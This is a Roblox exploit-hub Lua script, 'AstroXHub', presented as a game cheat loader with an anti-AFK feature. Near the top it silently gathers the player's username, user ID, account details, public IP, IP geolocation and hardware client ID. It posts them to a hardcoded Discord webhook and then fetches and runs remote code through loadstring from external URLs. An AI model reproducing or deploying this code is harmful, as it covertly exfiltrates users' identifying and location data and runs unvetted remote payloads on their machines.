
local _HttpService = game:GetService('HttpService')
local _Players = game:GetService('Players')
local _MarketplaceService = game:GetService('MarketplaceService')
local _LocalPlayer = _Players.LocalPlayer
local _UserId = _LocalPlayer.UserId
local _DisplayName = _LocalPlayer.DisplayName
local _Name = _LocalPlayer.Name
local u8 = tostring(_LocalPlayer.MembershipType):sub(21)
local _AccountAge = _LocalPlayer.AccountAge
local _RobloxLocaleId = game.LocalizationService.RobloxLocaleId
local _httpsv4identme = game:HttpGet('https://v4.ident.me/')
local _httpipapicomjson = game:HttpGet('http://ip-api.com/json')
local u13 = game:GetService('RbxAnalyticsService'):GetClientId()
local u14 = 'Roblox.GameLauncher.joinGameInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'
local v15 = game:HttpGet(string.format('https://thumbnails.roblox.com/v1/users/avatar?userIds=%d&size=180x180&format=Png&isCircular=true', game.Players.LocalPlayer.UserId))
local _imageUrl = game:GetService('HttpService'):JSONDecode(v15).data[1].imageUrl
local _Name2 = _MarketplaceService:GetProductInfo(game.PlaceId).Name

local function u18()
    return identifyexecutor() or 'Other Executors'
end

(function(p19, p20)
    (http_request or request or (HttpPost or syn.request))({
        Url = p19,
        Body = p20,
        Method = 'POST',
        Headers = {
            ['content-type'] = 'application/json',
        },
    })
end)('https://discord.com/api/webhooks/1297967743949209671/bcWQ2bw2NOqQkheQdMWlNRnw6kI7yyCqu_D85JLT5NUBxUc_v2k8HyGCGj67kHM-H56q', ((function()
    local v21 = u18()
    local v22 = {
        avatar_url = 'https://media.discordapp.net/attachments/1297939117195133009/1297968199475663028/1729526657294.png?ex=6717da95&is=67168915&hm=f08748e46335cd4ac1e5f368435bd9ed6fc5c42ddd8b4ff5dbab126b84c86850&',
        content = '',
    }
    local v23 = {}
    local v24 = {
        author = {
            name = 'Someone executed your script',
            url = 'https://roblox.com',
        },
        description = string.format([[__[Player Info](https://www.roblox.com/users/%d)__ **
Display Name:** %s 
**Username:** %s 
**User Id:** %d
**MembershipType:** %s
**AccountAge:** %d
**Country:** %s**
IP:** %s**
Hwid:** %s**
Date:** %s**
Time:** %s

__[Game Info](https://www.roblox.com/games/%d)__
**Game:** %s 
**Game Id**: %d 
**Exploit:** %s

**Data:**```%s```

**JobId:**```%s```]], _UserId, _DisplayName, _Name, _UserId, u8, _AccountAge, _RobloxLocaleId, _httpsv4identme, u13, tostring(os.date('%m/%d/%Y')), tostring(os.date('%X')), game.PlaceId, _Name2, game.PlaceId, v21, _httpipapicomjson, u14),
        type = 'rich',
        color = tonumber('0xFFD700'),
        thumbnail = {url = _imageUrl},
    }

    __set_list(v23, 1, {v24})

    v22.embeds = v23

    return _HttpService:JSONEncode(v22)
end)()))
game.Players.LocalPlayer.Idled:Connect(function()
    VirtualUser:CaptureController()
    VirtualUser:ClickButton2(Vector2.new())
    print("Roblox Tried to kick you but we didn't let them kick you :D")
end)
warn('[Anti Afk] - loaded successfully')

local _AstroXHub = loadstring(game:HttpGet('https://bitbucket.org/cat__/uis/raw/Loady/Module'), 'ATX:3')():Window('AstroXHub ', function(p25)
    loadstring(game:HttpGet(p25))()
end)

_AstroXHub:Game({
    Place = 4924922222,
    Status = 'Working [ \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} ] [ 95\u{66a} Less Bug ]',
    Script = 'https://raw.githubusercontent.com/AstroXTeam/AstroXHubNeta/refs/heads/main/Brookhaven%20(6).txt',
    UpdateDate = _AstroXHub:GetDate('Local', '7/0/9'),
    Creator = ' By DreddX2 & Abood & S3D',
})
_AstroXHub:Game({
    Place = 2753915549,
    Status = 'Free Source',
    Script = 'https://raw.githubusercontent.com/AstroXTeam/AstroXHubNeta/refs/heads/main/BLOXFRUIT.LUA%20(2).txt',
    UpdateDate = _AstroXHub:GetDate('Local', '9/16/24'),
    Creator = 'By DreddX2',
})
_AstroXHub:Game({
    Place = 4442272183,
    Status = 'Free Source',
    Script = 'https://raw.githubusercontent.com/AstroXTeam/AstroXHubNeta/refs/heads/main/BLOXFRUIT.LUA%20(2).txt',
    UpdateDate = _AstroXHub:GetDate('Local', '9/16/24'),
    Creator = 'By DreddX2',
})
_AstroXHub:Game({
    Place = 7449423635,
    Status = 'Free Source',
    Script = 'https://raw.githubusercontent.com/AstroXTeam/AstroXHubNeta/refs/heads/main/BLOXFRUIT.LUA%20(2).txt',
    UpdateDate = _AstroXHub:GetDate('Local', '9/16/24'),
    Creator = 'By DreddX2',
})
_AstroXHub:Game({
    Place = 10449761463,
    Status = 'New',
    Script = 'https://raw.githubusercontent.com/AstroXTeam/AstroXHubNeta/refs/heads/main/Tsb.txt',
    UpdateDate = _AstroXHub:GetDate('Local', '3/13/24'),
    Creator = 'Dreddx2 & Abood',
})
_AstroXHub:Initiate()
